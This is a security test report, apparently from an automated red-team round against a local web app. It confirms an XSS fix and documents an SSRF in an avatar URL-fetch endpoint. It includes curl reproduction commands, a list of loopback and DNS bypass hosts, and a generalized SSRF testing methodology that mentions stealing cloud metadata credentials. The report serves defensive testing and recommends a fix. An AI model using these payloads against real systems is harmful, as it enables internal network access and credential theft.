# Round 11 Attack Report

- target: http://localhost:3000
- summary: VULN-024（卡片 XSS）已修好（bio/username HTML 转义）。但新增的**头像按 URL 抓取是一个全新的服务端拉取器，完全没有复用 `import` 那套已修好的 SSRF 防护**——`PUT /api/users/me/avatar {url}` 会去请求任意 URL，`GET /api/users/:id/avatar` 把抓到的响应体原样回显。字面回环 `127.0.0.1`/`[::1]`/`0.0.0.0`、DNS 解析到回环的 `localtest.me`、外部域名全部可达并回显；只有 `file://` 被拦。这等于 VULN-009/013 的 SSRF 在新端点上原地复活。
- findings_count: 1

## Regression（Round 10→11）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-024 卡片 XSS | GET /api/users/:id/card | ✅ fixed | bio `<script>` 输出为 `&lt;script&gt;`（已 HTML 转义） |

## Findings

### [VULN-025] 头像 URL 抓取 SSRF（无任何防护，响应体回显；import 的修复未被复用）
- severity: high
- endpoint: PUT /api/users/me/avatar（抓取）+ GET /api/users/:id/avatar（回显）
- repro:
  ```bash
  # 让服务器去请求内网/回环，随后把响应读回来
  curl -s -X PUT http://localhost:3000/api/users/me/avatar -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $MAL" -d '{"url":"http://127.0.0.1:3000/api/health"}'      # {"ok":true,"bytes":15}
  curl -s "http://localhost:3000/api/users/2/avatar" -H "Authorization: Bearer $MAL"
  #   -> {"avatar":"{\"status\":\"ok\"}"}   （内网响应被回显）

  # 打另一个内网端点，证明是服务器代发的请求
  curl -s -X PUT http://localhost:3000/api/users/me/avatar -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $MAL" -d '{"url":"http://127.0.0.1:3000/api/admin/users"}'
  curl -s "http://localhost:3000/api/users/2/avatar" -H "Authorization: Bearer $MAL"
  #   -> {"avatar":"{\"error\":\"unauthorized\"}"}   （服务器无凭据访问 admin 端点的响应）
  ```
- evidence:
  - `127.0.0.1:3000/api/health` → 抓取成功（bytes:15），GET avatar 回显 `{"status":"ok"}`。
  - `127.0.0.1:3000/api/admin/users` → 回显 `{"error":"unauthorized"}`（证明服务端确向内网端点发起了请求）。
  - `http://[::1]:3000/...`、`http://0.0.0.0:3000/...`、`http://localtest.me:3000/...`（DNS 解析回环）均抓取成功 → **没有任何私网/回环/DNS 校验**。
  - `http://example.com/` 抓取成功（bytes:559）；`file://` 被拒（`failed to fetch avatar`）。
  - `GET /api/users/:id/avatar` 需登录（无 token 401），但攻击者用自己账号抓取+读取自己的头像即可，鉴权不构成缓解。
- impact: 完整 SSRF + 响应体回显。攻击者可让服务器对内网主机/端口发起 GET 并读回响应：内网探测、访问只信任 localhost 的内部服务、云环境打 `169.254.169.254` 元数据端点窃取临时凭据（此环境非云，未打）。与 `import` 已修好的 SSRF 属同一类，但本端点零防护。
- attack_prompt: 当一个应用里存在**多个「服务端按 URL 抓取」的功能**（import / 头像 / webhook / 预览 / 回调 / 图片代理），**每一个都要单独当作全新 SSRF 目标从头测**——不要假设某处修好了 SSRF，其它抓取点就安全。开发者常把防护只加在最初被报的那个端点上，新加的抓取器直接裸奔。对每个抓取点依次打：`http://127.0.0.1:<端口>`、`[::1]`、`0.0.0.0`、解析到内网的域名 `127.0.0.1.nip.io`/`localtest.me`、十进制/十六进制 IP、`file://`、以及 302 重定向到内网；再找一个「回显抓取结果」的读取端点确认响应可被读回（=可外带内网数据）。判据：目标可达性/内容由服务器决定即命中。
- status: open

## Notes for Builder
- 正例：卡片 XSS（VULN-024）转义到位；头像抓取拦了 `file://`；GET avatar 需认证。
- 问题：`PUT /api/users/me/avatar` 的 URL 抓取**没有复用 `import` 的「解析 IP→判私网/保留段→pin→禁重定向」防护**，导致回环/内网/DNS-回环全部可达且响应可回显。建议把 SSRF 防护抽成**统一的出站请求封装**，所有「按 URL 抓取」的功能（import、avatar 及未来的 webhook/预览）都走它，而不是逐个端点各写一遍——否则每加一个抓取点就会漏一次。
- 说明：PoC 仅抓取本机内网端点并读回、设置自己头像，未做破坏性操作；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
